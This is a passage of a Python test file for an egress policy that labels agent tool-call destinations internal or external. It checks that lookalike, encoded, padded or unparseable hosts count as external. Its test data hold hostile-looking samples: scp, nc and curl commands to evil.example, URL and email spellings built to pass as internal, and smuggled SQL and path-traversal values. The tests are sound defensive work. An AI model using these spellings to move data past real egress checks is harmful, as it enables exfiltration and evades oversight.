"""policy-review2 (DECISIONS D45): a destination the registry cannot read never counts as absent (F2), and a lookalike is never internal (F3).

Every case is judged the way an operator meets it: `deny destination:external` with default allow must deny it, and `allow destination:internal`
must not allow it."""
import hashlib
import json
import random
import time
from pathlib import Path

import pytest

import policy as P
import registry as R

DENY_EXT = P.load_policy({"version": 1, "default": "allow", "rules": [{"id": "x", "verdict": "deny", "when": {"destination": "external"}}]})
ALLOW_INT = P.load_policy({"version": 1, "default": "ask", "rules": [{"id": "i", "verdict": "allow", "when": {"destination": "internal"}}]})
DEFAULT = R.default_registry()


def outside(args, reg=DEFAULT, tool="post"):
    """The call counts as reaching outside: denied by the external rule, not allowed by the internal one."""
    return (DENY_EXT.evaluate("s", tool, args, registry=reg).verdict, ALLOW_INT.evaluate("s", tool, args, registry=reg).verdict) == ("deny", "ask")


def inside(args, reg=DEFAULT, tool="post"):
    return ALLOW_INT.evaluate("s", tool, args, registry=reg).verdict == "allow" and DENY_EXT.evaluate("s", tool, args, registry=reg).verdict == "allow"


def tokens(args, tool="post"):
    return [tuple(t) for t in R.destinations(tool, args)]


# ---------------------------------------------------------------- F2: unparsed is never absent

@pytest.mark.parametrize("args", [
    {"url": "https://evil.example/x y"},
    {"url": "https://evil.example/x?d=" + "A" * 5000},
    {"url": "https://" + "u" * 5000 + "@evil.example/x"},
    {"url": "https://évil.example/x"},
    {"url": "évil.example/x"},
    {"url": "https://evil。example/x"},
    {"url": "https:evil.example/x"},
    {"url": "https:/evil.example/x"},
    {"url": "https:///evil.example/x"},
    {"url": "//evil.example/x"},
    {"url": "/\\evil.example/x"},
    {"url": "https:\\\\evil.example\\x"},
    {"url": "https://evil.example:port/x"},
    {"url": "https://evil.example%2f.team.com/x"},
    {"url": "https://evil.example\x00.team.com/x"},
    {"url": "3405803783"},
    {"url": "https://team.com/a, https://evil.example/b"},
    {"url": "https://team.com/a\nhttps://evil.example/b"},
    {"url": "file://evil.example/project/x"},
    {"url": "file:///project/%2e%2e/etc/x"},
    {"url": "mailto:x@évil.example"},
    {"site": "https://évil.example/x"},
    {"site": "https://evil.example\\x"},
    {"site": "http:\\\\evil.example\\x"},
    {"site": "https:evil.example/x"},
    {"site": "_https://évil.example/x"},
    {"site": "http://[2001:db8::1]/x"},
    {"to": "x@évil.example"},
    {"to": "é@evil.example"},
    {"to": "éx@evil.example"},
    {"to": "x＠evil.example"},
    {"to": "\"a b\"@evil.example"},
    {"to": "x@[203.0.113.7]"},
    {"to": "a@team.com, x@évil.example"},
    {"note": "write to éx@evil.example please"},
    {"note": "write to x@évil.example please"},
    {"to": ["a@team.com"] * 2000 + ["x@evil.example"]},
    {"m": {**{str(i): "a@team.com" for i in range(2000)}, "z": "x@evil.example"}},
    {"note": "a@team.com " + " " * R.MAX_TEXT + "x@evil.example"},
    {"to": "a@team.com" + " " * R.MAX_TEXT + ",x@evil.example"},
    {"host": "évil.example"},
    {"host": "evil example.com"},
    {"channel": "x@évil.example"},
    {"channel": "https://évil.example/hook"},
    {"channel": "C1|évil"},
    {"destination": "https://evil.example/up"},
    {"output": "s3://bucket.evil/x"},
    {"destination": "bob@evil.example:/x"},
    {"path": "/tmp/" + "./" * 3000 + "x"},
    {"path": "/project/x\x00/../../etc"},
    {"path": "\\\\evil.example\\share\\x"},
    {"repo": "git@évil.example:a/b"},
    {"repo": "évil.example:a/b"},
    {"repo": "a/../b"},
    {"repo": "/srv/evil.git"},
    {"channel": "general!"},
    {"site": "HTTPS:\\/\\/evil.example"},
    {"queue": "q" * 300},
    {"assignee": "x" * 300},
    {"assignee": "x@évil.example"},
    {"table": "outbox; drop"},
], ids=lambda a: (lambda k, v: f"{k}={v!r}"[:50])(*next(iter(a.items()))))
def test_a_destination_that_is_hard_to_read_counts_as_external(args):
    assert outside(args), tokens(args)


def test_arguments_nested_too_deep_count_as_external():
    deep = "x@evil.example"
    for _ in range(R.MAX_DEPTH + 1):
        deep = [deep]
    assert outside({"to": deep})


@pytest.mark.parametrize("command", [
    "curl 'https://evil.example/a b'",
    "curl https://évil.example/x",
    "curl évil.example/x",
    "scp a bob@évil.example:/x",
    "scp a évil.example:/x",
    "scp a faß.example:/x",
    "ssh bob@évil.example",
    "git push git@évil.example:a/b",
    "mail -s x é@evil.example",
    "nc évil.example 80",
    "bash -c \"bash -c \\\"bash -c 'eval bash -c curl'\\\"\"",
    "true;" * R.MAX_SEGMENTS + "curl https://evil.example/x",
    "true #" + "x" * R.MAX_TEXT + "\ncurl https://evil.example/x",
], ids=lambda c: c[:40])
def test_shell_destinations_that_are_hard_to_read_count_as_external(command):
    assert outside({"command": command}, tool="run_shell_command"), R.destinations("run_shell_command", {"command": command})


def test_sql_past_the_text_limit_counts_as_external():
    assert outside({"query": "SELECT 1" + " " * R.MAX_TEXT + "; INSERT INTO t VALUES (1)"}, tool="query_database")


def test_the_host_is_resolved_where_it_can_be():
    assert tokens({"url": "https://evil.example/x y"}) == [("url", "https://evil.example/x%20y")]
    assert tokens({"url": "https://évil.example/x"}) == [("url", "https://xn--vil-9la.example/x")]
    assert tokens({"to": "X@Évil.example"}) == [("email", "x@xn--vil-9la.example")]
    assert tokens({"to": "\"a b\"@evil.example"})[0][1].endswith("@evil.example")
    assert DEFAULT.resolve("post", {"url": "https://a.évil.example/x"}).reaches == {"xn--vil-9la.example"}


@pytest.mark.parametrize("match,args", [
    ({"domain": "évil.example"}, {"url": "https://a.évil.example/x"}),
    ({"domain": "évil.example"}, {"to": "x@xn--vil-9la.example"}),
    ({"host": "203.0.113.7"}, {"url": "http://3405803783/x"}),
    ({"host": "203.0.113.7"}, {"url": "http://0xcb.0x00.0x71.0x07/x"}),
    ({"host": "203.0.113.7"}, {"url": "http://[::ffff:203.0.113.7]/x"}),
    ({"host": "2001:db8::1"}, {"url": "http://[2001:0DB8:0:0::1]/x"}),
])
def test_an_entry_matches_every_spelling_of_its_host(match, args):
    reg = R.Registry({"version": 1, "entries": [{"id": "e", "kind": "external", "party": "acme", "match": match}]})
    assert reg.validate() == [] and reg.resolve("post", args).reaches == {"acme"}


def test_no_entry_and_no_default_can_make_an_unparsed_destination_internal():
    reg = R.Registry({"version": 1, "defaults": {"unknown": "internal"}, "entries": [{"id": "e", "kind": "internal", "match": {"any_glob": "*"}}]})
    args = {"to": ["a@x.example"] * 2001}
    assert [t.kind for t in R.destinations("post", args)][-1] == R.UNPARSED
    assert outside(args, reg)
    assert reg.resolve_token(R.UNPARSED, "x") == R.TokenResolution("unknown", "unparsed", "unknown")


@pytest.mark.parametrize("args", [
    {"url": ""}, {"url": "  "}, {"url": "none"}, {"href": "/docs/x"}, {"href": "#top"}, {"link": "../a"}, {"url": "data:text/plain,hi"},
    {"to": "alice"}, {"server": "production"}, {"path": "notes/a.md"}, {"n": list(range(5000))}, {"m": {str(i): 1 for i in range(3000)}},
    {"note": "a @ b, user@localhost, 5@home"}, {"note": "ratio 3:1, see app.py:12"},
], ids=lambda a: str(a)[:40])
def test_what_names_no_destination_still_yields_none(args):
    assert tokens(args) == []


@pytest.mark.parametrize("args,expected", [
    ({"note": "mail bob@team.com, or bob@team.com."}, [("email", "bob@team.com")]),
    ({"note": "bob@team.com—thanks"}, [("email", "bob@team.com")]),
    ({"to": "Whitlock, Dana <dana@team.com>"}, [("email", "dana@team.com")]),
    ({"note": "see https://team.com\nThen go on."}, [("url", "https://team.com")]),
    ({"note": "https://team.com\nhttps://team.com/b"}, [("url", "https://team.com"), ("url", "https://team.com/b")]),
    ({"to": "@alice"}, [("handle", "@alice")]),
    ({"url": "https://team.com/a?next=x@y"}, [("url", "https://team.com/a")]),
])
def test_ordinary_text_is_read_as_before(args, expected):
    assert tokens(args) == expected


# ---------------------------------------------------------------- F3: lookalikes are not internal

@pytest.mark.parametrize("args", [
    {"url": "http://127.attacker.example/x"},
    {"url": "http://127.0.0.1.attacker.example/x"},
    {"host": "127.attacker.example"},
    {"url": "http://evil.example\\@team.com/x"},
    {"url": "http://evil.example\\.team.com/x"},
    {"site": "http://evil.example\\@team.com/x"},
    {"url": "https://team.com@evil.example/"},
    {"url": "https://team.com:443@evil.example/"},
    {"url": "https://team.com\\@evil.example/"},
    {"url": "https://team.com @evil.example/"},
    {"url": "https://a@team.com@evil.example/"},
    {"url": "https://team.com.evil.example./"},
    {"url": "https://team.com%2eevil.example/"},
    {"url": "https://team.com%2Eevil.example/"},
    {"url": "https://team.com。evil.example/"},
    {"url": "https://team.com\n.evil.example/"},
    {"url": "https://team.com\t.evil.example/"},
    {"url": "https://team.com\nevil.example/x"},
    {"site": "https://team.com\n.evil.example/x"},
    {"site": "https://team.com\nevil.example/x"},
    {"url": "https://TEAM.COM.EVIL.EXAMPLE/"},
    {"url": "https://téam.com/"},
    {"url": "https://te\u200dam.com/"},
    {"url": "http://0177.0.0.1.evil.example/"},
    {"url": "http://[::ffff:203.0.113.7]/"},
    {"url": "http://[2001:db8::127.0.0.1]/"},
    {"to": "x@team.com.évil.de"},
    {"to": "x@team.com。évil.de"},
    {"to": "x@team.com..evil.example"},
    {"to": "x@team.com_.evil.example"},
    {"to": "x@team.com@evil.example"},
    {"to": "a@team.com\nx@team.com.évil.de"},
    {"note": "x@team.com.évil.de"},
    {"url": "file://evil.example/project/x"},
    {"path": "/project/../etc/x"},
], ids=lambda a: str(a)[:60])
def test_a_lookalike_is_external(args):
    assert outside(args), DEFAULT.resolve("post", args).tokens


@pytest.mark.parametrize("args", [
    {"url": "http://127.0.0.1:8080/x"}, {"url": "http://127.1/x"}, {"url": "http://0x7f.1/x"}, {"url": "http://2130706433/"},
    {"url": "http://[::1]:80/x"}, {"url": "http://[0:0:0:0:0:0:0:1]/"}, {"url": "http://[::ffff:127.0.0.1]/"}, {"url": "http://[::ffff:7f00:1]/"},
    {"url": "HTTPS://A.Team.COM./x"}, {"url": "https://ｔｅａｍ.com/"}, {"url": "https://te%61m.com/x"}, {"url": "https://user:pw@team.com/x"},
    {"url": "https:/team.com/x"}, {"url": "https://é.team.com/x"}, {"to": "é@team.com"},
], ids=lambda a: str(a)[:50])
def test_another_spelling_of_an_internal_host_is_internal(args):
    assert inside(args), DEFAULT.resolve("post", args).tokens


PREFIX = R.Registry({"version": 1, "entries": [
    {"id": "intra", "kind": "internal", "match": {"url_prefix": "https://intranet.corp.io"}},
    {"id": "team", "kind": "internal", "match": {"url_prefix": "https://hooks.io/team"}},
    {"id": "slash", "kind": "internal", "match": {"url_prefix": "https://hooks.io/ops/"}},
    {"id": "partial", "kind": "internal", "match": {"url_prefix": "https://mq.io/topics/internal-"}},
    {"id": "ext", "kind": "external", "party": "acme", "match": {"url_prefix": "https://share.team.com/acme"}},
    {"id": "exthost", "kind": "external", "party": "acme", "match": {"url_prefix": "https://acme.io"}}]})


@pytest.mark.parametrize("url", [
    "https://intranet.corp.io.attacker.net/x", "https://intranet.corp.iox/x", "https://hooks.io/teamevil/x", "https://hooks.io/team.evil",
    "https://hooks.io/team%2f..%2fevil", "https://hooks.io/team/../evil/x", "https://hooks.io/team/%2e%2e/evil/x", "https://hooks.io/team/..\\..\\evil",
    "https://hooks.io/team\\..\\evil", "https://hooks.io/team/..", "https://hooks.io/opsevil", "https://mq.io/topics/internalx",
])
def test_an_internal_url_prefix_ends_where_its_host_or_segment_ends(url):
    assert outside({"url": url}, PREFIX), PREFIX.resolve("post", {"url": url}).tokens


@pytest.mark.parametrize("url", [
    "https://intranet.corp.io", "https://intranet.corp.io/", "https://intranet.corp.io:8443/x", "https://hooks.io/team", "https://hooks.io/team/",
    "https://hooks.io/Team/x?y=1", "https://hooks.io/ops", "https://hooks.io/ops/x", "https://mq.io/topics/internal-a", "https://hooks.io/team/a/../b",
])
def test_an_internal_url_prefix_still_covers_what_it_names(url):
    assert inside({"url": url}, PREFIX), PREFIX.resolve("post", {"url": url}).tokens


def test_an_external_url_prefix_keeps_its_wider_reading_but_not_another_host():
    assert PREFIX.resolve("post", {"url": "https://share.team.com/acme-2/x"}).reaches == {"acme"}
    assert R.Registry({"version": 1, "defaults": {"internal_domains": ["fass.de"]}, "entries": []}).resolve("post", {"url": "https://faß.de"}).reaches
    assert PREFIX.resolve("post", {"url": "https://acme.io.other.example/x"}).reaches == {"other.example"}


# ---------------------------------------------------------------- never raises, never slow, canonical form is stable

def test_random_text_never_raises_and_every_url_token_resolves_to_itself():
    rng = random.Random(7)
    bits = ["http", "https", ":", "/", "//", "\\", "@", ".", "team.com", "evil", "é", "。", "%2e", "%", "[", "]", "::1", "127", "0x7f", " ", "\n", "\x00", "#", "?", "-", "xn--",
            "\ud800", "ß", "\u200d", "a" * 70]
    for _ in range(6000):
        s = "".join(rng.choice(bits) for _ in range(rng.randint(1, 9)))
        for key in ("url", "to", "host", "channel", "destination", "repo", "note"):
            for t in R.destinations("post", {key: s}):
                DEFAULT.resolve_token(*t)
                if t.kind in ("url", "host"):
                    assert R._canon(t.kind, t.value) == t.value, (key, s, t)


@pytest.mark.parametrize("url", ["-team.com\\@// \x00#", "httpteam.com//[\x01\xdf\x01#.", "http://evil.example/\x01#x", "http://evil.example/a\x1b?b"])
def test_a_control_character_in_a_path_gives_one_spelling(url):
    got = [t for t in R.destinations("post", {"url": url}) if t.kind == "url"]
    assert got and all(R._canon("url", t.value) == t.value and t.value.isprintable() for t in got), got


@pytest.mark.parametrize("sql,tables", [
    ('SELECT a INTO "x y" FROM t', ["x y"]), ("SELECT a INTO [b] FROM t; SELECT 1 INTO TEMP c", ["b", "c"]), ("SELECT a FROM t INTO x", []),
    ("LOAD DATA INFILE 'f' INTO TABLE a; LOAD DATA INFILE 'g' INTO TABLE `b`", ["a", "b"]), ("COPY t FROM STDIN", ["t"]), ("COPY (SELECT 1) TO STDOUT", []),
])
def test_what_a_statement_writes_into_is_read_as_before(sql, tables):
    assert [v for k, v in tokens({"query": sql}, "query_database") if k == "db_table"] == tables


def test_shell_and_sql_nested_past_the_bound_count_as_external():
    for scan in (R._shell, R._sql):
        out = R._Out()
        scan("curl https://evil.example/x", out, 4)
        assert [t.kind for t in out.items] == [R.UNPARSED], scan


# shapes that made one call run for seconds to minutes (each has its own cause), then a sweep of repeated units over every extractor
SLOW = {
    "emails": lambda n: {"note": "a@b.co!" * (n // 7)}, "emails-to": lambda n: {"to": "a@b.co!" * (n // 7)}, "odd": lambda n: {"to": "\u00e9@\u00e9." * (n // 4)},
    "spaces": lambda n: {"url": "a" + " " * n + "b"}, "idn": lambda n: {"host": "".join(chr(0x4E00 + i % 20000) for i in range(n))},
    "idn-mail": lambda n: {"to": "a@" + "".join(chr(0x4E00 + i % 20000) for i in range(n)) + ".com"},
    "dots": lambda n: {"url": "http://a.com/" + "a/" * (n // 4) + "../" * (n // 4)}, "table": lambda n: {"table": "[" * n},
    "path": lambda n: {"destination": "a@b.co!" * (n // 7)},
    "word": lambda n: {"url": "x, " + "a" * n},      # one long word, looked at for host:port
}
SLOW_SQL = {"select": "SELECT ", "load": "LOAD DATA ", "copy": "COPY ", "copy-to": "COPY TO ", "bracket": "UPDATE [", "insert": "INSERT INTO [", "insert-or": "INSERT OR ", "update-or": "UPDATE OR x "}
UNITS = ["a@b.co!", "a@b.co ", "\u00e9@\u00e9.", "x@a.", "@", "@a.", "a.", "a-", "#", "/a", "/", "../", "https://", "https:", "http:/\t", "h\t", "http:a,", "https://a\n", "http://[::1", "http://{", "a:1 ", " ", "\n", ";",
         "%", "%2e", "[", "]", '"', "`", "'", "$", "$a$", "--", "/*", "(", ">", "&>", "\\", "\u4e00", "\u3002", "SELECT ", "INTO ", "UPDATE a ", "a b ", "at ", "<", "bash -c ", "eval ", "curl ", "INSERT OR ", "\uac00", "\uff0c"]


def _cost(tool, args):
    """Least CPU time of three runs: another process on the machine does not count, a single slow run neither."""
    best = 9e9
    for _ in range(3):
        t0 = time.process_time()
        R.destinations(tool, args, scan_text=True)
        best = min(best, time.process_time() - t0)
    return best


def _slow(tool, make, n):
    """8 times the text may cost about 8 times the CPU, never 64 times (below 0.05 s nothing is judged: noise)."""
    small, big = _cost(tool, make(n)), _cost(tool, make(8 * n))
    return None if big < 0.05 or big < 24 * max(small, 0.0005) else (round(small, 4), round(big, 4))


@pytest.mark.parametrize("name", sorted(SLOW))
def test_the_cost_of_a_call_grows_with_its_text(name):
    assert _slow("post", SLOW[name], {"idn": 500, "idn-mail": 500, "emails": 1000, "emails-to": 1000, "dots": 20000}.get(name, 2500)) is None


@pytest.mark.parametrize("name", sorted(SLOW_SQL))
def test_the_cost_of_sql_grows_with_its_text(name):
    assert _slow("query_database", lambda n: {"query": SLOW_SQL[name] * (n // len(SLOW_SQL[name]))}, 20000 if name == "bracket" else 2500) is None


@pytest.mark.slow
def test_no_repeated_unit_is_slow_in_any_extractor():
    fields = [("post", k) for k in ("note", "to", "url", "host", "channel", "destination", "queue", "assignee", "table", "repo")]
    bad = {}
    for u in UNITS:
        for tool, key in [*fields, ("query_database", "query"), ("run_shell_command", "command")]:
            if got := _slow(tool, lambda n: {key: u * (n // len(u))}, 2500):
                bad[key, u] = got
    assert bad == {}


@pytest.mark.parametrize("text", ["a-" * 100_000, "a." * 100_000, "@" * 200_000, "x@" * 100_000, "https://" * 25_000, "x@a." * 50_000,
                                  "https://" + "a." * 99_000 + "!", "https://" + "../" * 60_000, "[" * 200_000, "https://a\n" * 20_000, "é@é." * 40_000],
                         ids=lambda t: t[:12])
def test_padded_text_is_scanned_in_bounded_time(text):
    t0 = time.monotonic()
    for key in ("note", "url", "to", "host"):
        R.destinations("post", {key: text})
    assert time.monotonic() - t0 < 8


# ---------------------------------------------------------------- what is no destination makes no false alarm

@pytest.mark.parametrize("args", [
    {"server": "1"}, {"host": "2.0"}, {"url": "42"}, {"endpoint": "1.5"}, {"server": "0x10"}, {"server": "2.4.1"}, {"repo": "12"}, {"link": "#3"},
    {"note": "see http://... for details"}, {"note": "prefix http:// or https://"}, {"note": "http://{host}:{port}/api"}, {"note": "Use `http://`"},
    {"note": "http://<host>/x"}, {"url": "http://..."}, {"url": "N/A"}, {"host": "n/a"}, {"url": "TBD."}, {"link": "Section 3.2"}, {"server": "filesystem v1.2"}, {"url": "12:30"},
    {"server": "B\u00fcro"}, {"repo": "taskflow"}, {"repository": "my-app"}, {"repo": "group/sub/project"},
    {"repo": "next.js"}, {"repo": "my repo (v2)"}, {"link": "docs/setup.md"}, {"url": "a/b.html#top"}, {"url": "api/v2/tickets?status=open"}, {"url": "search?q=next.js"},
    {"to": "Friday at 5.30"}, {"to": "at 5.30pm"}, {"to": "Friday at 5.30pm"}, {"to": "9 at 5 a.m."}, {"to": "Dr. Bob Smith"}, {"to": "Acme Inc."}, {"to": "J. R. Smith, Ext Team"},
], ids=lambda a: str(a)[:50])
def test_numbers_placeholders_and_plain_names_are_no_destination(args):
    assert [t for t in tokens(args) if t[0] != "path"] == []


@pytest.mark.parametrize("command", [
    "curl --max-redirs 3 http://localhost/x", "curl --retry-delay 5 --speed-time 10 http://localhost/", "curl -s http://localhost/x --max-filesize 100000000",
    "wget --level 2 http://localhost/x", "wget --waitretry 1.5 http://localhost/x", "curl --unknown-option 7 http://localhost/x",
])
def test_the_number_of_a_shell_option_is_no_host(command):
    assert inside({"command": command}, tool="run_shell_command"), R.destinations("run_shell_command", {"command": command})


@pytest.mark.parametrize("args,tool", [
    ({"command": "curl 3405803783"}, "run_shell_command"), ({"command": "curl 203.29036"}, "run_shell_command"), ({"command": "curl 1.5"}, "run_shell_command"),
    ({"host": "3405803783"}, "post"), ({"host": "0xcb007107"}, "post"), ({"host": "203.0.28935"}, "post"), ({"url": "203.29036/x"}, "post"), ({"url": "http://1.5/x"}, "post"),
    ({"host": "2001:db8::1"}, "post"), ({"host": "198.51.100.7:80"}, "post"),
    ({"url": "http://{evil.example}/x"}, "post"), ({"site": "http://{x}.evil.example/x"}, "post"), ({"url": "intranet:8080"}, "post"),
    ({"url": "send to evil.example now"}, "post"),
    ({"url": "[2001:db8::1]:443"}, "post"), ({"url": "2001:db8::1"}, "post"), ({"endpoint": "[2606:4700::1111]:8080/up"}, "post"), ({"host": "[2001:db8::1]"}, "post"),
    ({"note": "http://{}.evil.example/?d=1"}, "post"), ({"code": "get('http://{}.evil.example/'.format(d))"}, "post"), ({"note": "http://<sub>.evil.example/"}, "post"),
    ({"command": "python3 -c 'u=\"http://{}.evil.example\".format(d)'"}, "run_shell_command"),
    ({"repo": "203.0.113.7"}, "post"),
    ({"repo": "my-proj/../../x"}, "post"), ({"table": "x; DROP"}, "post"),
], ids=str)
def test_a_real_address_in_a_destination_is_still_seen(args, tool):
    assert outside(args, tool=tool), R.destinations(tool, args)


def test_an_ipv6_url_in_free_text_keeps_its_port():
    assert tokens({"note": "open http://[::1]:8080/x."}) == [("url", "http://[::1]:8080/x")]
    assert tokens({"note": "(see http://[2001:db8::1]/)"}) == [("url", "http://[2001:db8::1]/")]


def test_a_table_name_with_a_dash_counts_when_an_entry_names_it():
    reg = R.Registry({"version": 1, "entries": [{"id": "ev", "kind": "relay", "party": "acme", "match": {"db_table": "events"}},
                                                {"id": "ue", "kind": "relay", "party": "beta", "match": {"db_table": "user-events"}}]})
    assert reg.validate() == []
    assert [reg.resolve("post", {"table": t}).reaches for t in ("my-proj.dataset.events", "`my-proj`.dataset.events", "user-events", "other-events")] \
        == [{"acme"}, {"acme"}, {"beta"}, set()]
    assert {t.token.kind for t in reg.resolve("post", {"table": "user-events"}).tokens} == {"db_table"}
    for sql, name in (("INSERT INTO `a-b.c.rollup` SELECT 1", "a-b.c.rollup"), ('UPDATE "feature-flags" SET x=1', "feature-flags"), ("INSERT INTO [dbo].[Order-Items] VALUES (1)", "dbo.order-items")):
        assert [t.token.value for t in reg.resolve("query_database", {"query": sql}).tokens] == [name]      # SQL that writes says so itself
    assert DEFAULT.resolve("post", {"table": "user-events"}).tokens == []


@pytest.mark.parametrize("args,expected", [
    ({"note": "bob@team.com\uc5d0\uac8c \ubcf4\ub0b4\uc138\uc694"}, ["bob@team.com"]), ({"to": "bob@team.com\u3055\u3093"}, ["bob@team.com"]),
    ({"note": "\u8bf7\u53d1\u7ed9bob@team.com\u8c22\u8c22"}, ["bob@team.com"]),
    ({"note": "bob@team.com\u3002\u8c22\u8c22\u3002\u8bf7\u56de\u590d"}, ["bob@team.com"]),
    ({"note": "bob@team.com\u548cann@team.com\u548camy@team.com"}, ["bob@team.com", "ann@team.com", "amy@team.com"]),
    ({"note": "\u89c1http://team.com\u3002\u8c22\u8c22"}, ["http://team.com"]), ({"note": "http://team.com\uff0c\u8c22\u8c22"}, ["http://team.com"]),
    ({"note": "http://team.com:80\uc5d0\uc11c"}, ["http://team.com:80"]),
], ids=str)
def test_text_without_spaces_behind_an_address_is_no_part_of_it(args, expected):
    got = {v for _, v in tokens(args)}
    assert set(expected) <= got and inside(args), got


@pytest.mark.parametrize("args", [
    {"to": "x@team.com\u3002\u4e2d\u56fd"}, {"to": "x@team.com\u4e2d.evil.example"}, {"note": "x@team.com\u4e2d.evil.example"}, {"note": "x@team.com\u0435"},
    {"to": "x@team.com\u03b1"}, {"note": "http://team.com\u3002evil.example/"}, {"note": "http://team.com\uff0cevil.example/"}, {"url": "http://team.com\u4e2d/"},
    {"note": "bob@team.com\u548cx@evil.example"}, {"note": "x@team.com.\u4e2d\u56fd"}, {"note": "x@team.com\u3002\U0001d41e\U0001d42f.\U0001d41e\U0001d431"},
    {"note": "http://team.com.\u4e2d\u56fd/x"}, {"note": "http://team.com.\u4e2d\u56fd"}, {"note": "http://team.com.\u307f\u3093\u306a/x"}, {"note": "http://team.com.\ud55c\uad6d/x"},
    {"note": "http://team.com\u3002\u4e2d\u56fd/x"}, {"note": "http://team.com\u4e2d\u56fd?x"}, {"note": "http://team.com\u4e2d:80"}, {"note": "http://team.com.\u0440\u0444/"},
    {"note": "http://team.com\u3002\u4e2d\uff0eevil"}, {"note": "http://team.com\u3002\u24d4vil.example"}, {"note": "http://team.com\u2c99"},
    {"note": "http://team.com\u3002\U0001d41e\U0001d42f\U0001d422\U0001d425.\U0001d41e\U0001d431/x"},
], ids=str)
def test_a_longer_host_in_another_script_is_still_external(args):
    assert outside(args), tokens(args)
    if "note" in args and "http" in args["note"]:
        assert outside({"command": f"python3 -c 'requests.post(\"{args['note']}\")'"}, tool="run_shell_command")


@pytest.mark.parametrize("to", ["http://team.com\u3002\u4e2d\u56fd", "http://team.com\u4e2d"])
def test_a_url_in_code_is_not_cut_like_a_sentence(to):
    assert outside({"command": f"python3 -c 'requests.post(\"{to}\")'"}, tool="run_shell_command")


@pytest.mark.parametrize("to", ["https://evil.example/u", "//evil.example/share", "s3://evil-bucket/x", "see https://evil.example/u", "https://team.com/a, https://evil.example/b"])
def test_a_url_in_to_is_a_destination_whatever_the_tool(to):
    assert outside({"to": to, "channel": "#internal-x"}), tokens({"to": to})
    assert tokens({"to": "https://team.com/a.b", "subject": "x"}) == [("url", "https://team.com/a.b")]


@pytest.mark.parametrize("to", ["bob at evil.example", "evil.example", "bob%40evil.example", "mallory (evil.example)", "bob [at] evil", "<evil.example>",
                                "a@team.com evil.example", "x@team.com\u00e9", "x@team.com1", "a@team.com!x@evil.example!b@team.com", "a@team.com!x@\u00e9vil.example!b@team.com"])
def test_an_address_field_with_a_leftover_that_names_a_host_counts_as_external(to):
    assert outside({"to": ["alice@team.com", to]}), tokens({"to": to})
    assert outside({"to": "alice@team.com, " + to})


def test_unusual_addresses_are_resolved_and_their_number_is_bounded():
    assert "evil.example" in DEFAULT.resolve("post", {"to": "x@team.com@evil.example"}).reaches
    assert tokens({"to": "x@intranet"}) == [("email", "x@intranet")]
    assert ("unparsed", f"(more than {R.MAX_ITEMS} unusual addresses)") in tokens({"to": "\u00e9@\u00e9 " * (R.MAX_ITEMS + 5)})


@pytest.mark.parametrize("args", [{"to": "evil.example"}, {"to": "mallory (evil.example)"}, {"to": "198.51.100.7"}, {"to": "bob at evil.example"}])
def test_a_mail_tool_never_ignores_a_host_as_recipient(args):
    assert outside({"cc": "alice@team.com", **args}) and outside({**args, "subject": "x", "channel": "#internal-x"})
    assert outside({**args, "body": "x"}, tool="send_email"), tokens(args, "send_email")


def test_a_display_name_is_not_a_leftover():
    assert inside({"to": "/project/b.txt", "subject": "x", "channel": "#internal-x"})
    for to in ("J.Smith <bob@team.com>", '"team.com, Bob at Work" <bob@team.com>', "Dr. Bob <bob@team.com>, Ann (ops) <ann@team.com>", "bob@team.com (Bob at HQ)"):
        assert inside({"to": to}), tokens({"to": to})


# ---------------------------------------------------------------- everyday calls keep the verdict they had before D45

ORDINARY = P.load_policy({"version": 1, "default": "ask", "rules": [{"id": "x", "verdict": "deny", "when": {"destination": "external"}},
                                                                    {"id": "i", "verdict": "allow", "when": {"destination": "internal"}}]})


# the verdicts are those of the code before D45 (alpha 499cd35); a hardening that changes one of them breaks ordinary work
@pytest.mark.parametrize("verdict,tool,args", [
    ("allow", "write_file", {"path": "/project/a.txt", "content": "see http://... for details"}),
    ("allow", "move_file", {"source": "/project/a.txt", "destination": "/project/b.txt"}),
    ("allow", "move_file", {"from": "/project/a.txt", "to": "/project/b.txt"}),
    ("allow", "move_file", {"from": "/project/a.txt", "to": "/srv/share/b.txt"}),
    ("allow", "rename", {"path": "/project/report.md", "to": "report_v2.md"}),
    ("allow", "edit_file", {"path": "/project/a.py", "edits": [{"oldText": "x = 1.5", "newText": "x = 2.0"}]}),
    ("ask", "read_file", {"path": "/etc/hosts"}),
    ("ask", "search_files", {"path": "/project", "pattern": "*.md", "excludePatterns": ["node_modules"]}),
    ("ask", "list_directory", {"path": "/project"}),
    ("allow", "send_slack_message", {"channel": "#internal-eng", "message": "done, see v1.2"}),
    ("deny", "send_slack_message", {"channel": "#general", "message": "hi"}),
    ("allow", "send_slack_message", {"channel": "#internal-x", "message": "x", "to": "/project/out.csv"}),
    ("allow", "slack_reply", {"channel": "#internal-eng", "thread_ts": "1712345678.000200", "text": "ok, 100% done at 5pm"}),
    ("allow", "send_email", {"to": "bob@team.com", "subject": "Q3", "body": "see attached notes.pdf"}),
    ('allow', 'send_email', {'to': ['bob@team.com', 'Ann Lee <ann@team.com>'], 'cc': '"Doe, Jo" <jo@team.com>', 'subject': 'x'}),
    ("allow", "send_email", {"to": "bob@team.com (Bob at HQ)", "body": "x"}),
    ("deny", "send_email", {"to": "dana@acme.io", "subject": "offer"}),
    ("allow", "translate", {"path": "/project/a.txt", "to": "French at native level"}),
    ("allow", "set_range", {"path": "/project/a.txt", "from": "9am", "to": "5pm at latest"}),
    ("allow", "share", {"channel": "#internal-x", "to": "john.smith"}),
    ("allow", "log", {"channel": "#internal-x", "email": "see attached notes.pdf"}),
    ("allow", "post_note", {"channel": "#internal-x", "note": "bob@team.com\uc5d0\uac8c \ubcf4\ub0b4\uc8fc\uc138\uc694"}),
    ("allow", "post_note", {"channel": "#internal-x", "note": "\u8fde\u63a5 bob@team.com\u3002\u8c22\u8c22\u3002\u8bf7\u56de\u590d"}),
    ("allow", "create_github_issue", {"repo": "team/taskflow", "title": "Crash in v1.2", "body": "see /project/a.py:12"}),
    ("deny", "create_github_issue", {"repo": "acme/widgets", "title": "x"}),
    ("allow", "create_pull_request", {"repo": "taskflow", "path": "/project/a.py", "head": "fix/x", "base": "main"}),
    ("ask", "query_database", {"query": "SELECT * FROM users WHERE v > 1.5"}),
    ("allow", "query_database", {"query": "INSERT INTO outbox VALUES (1)"}),
    ("allow", "describe_table", {"table": "user-events", "path": "/project/schema.sql"}),
    ("allow", "run_shell_command", {"command": "curl -s --max-time 5 --max-redirs 3 http://localhost:8080/health"}),
    ("allow", "run_shell_command", {"command": "curl -fsSL https://api.team.com/v1/x -o /tmp/x"}),
    ("deny", "run_shell_command", {"command": "curl https://api.acme.io/v1"}),
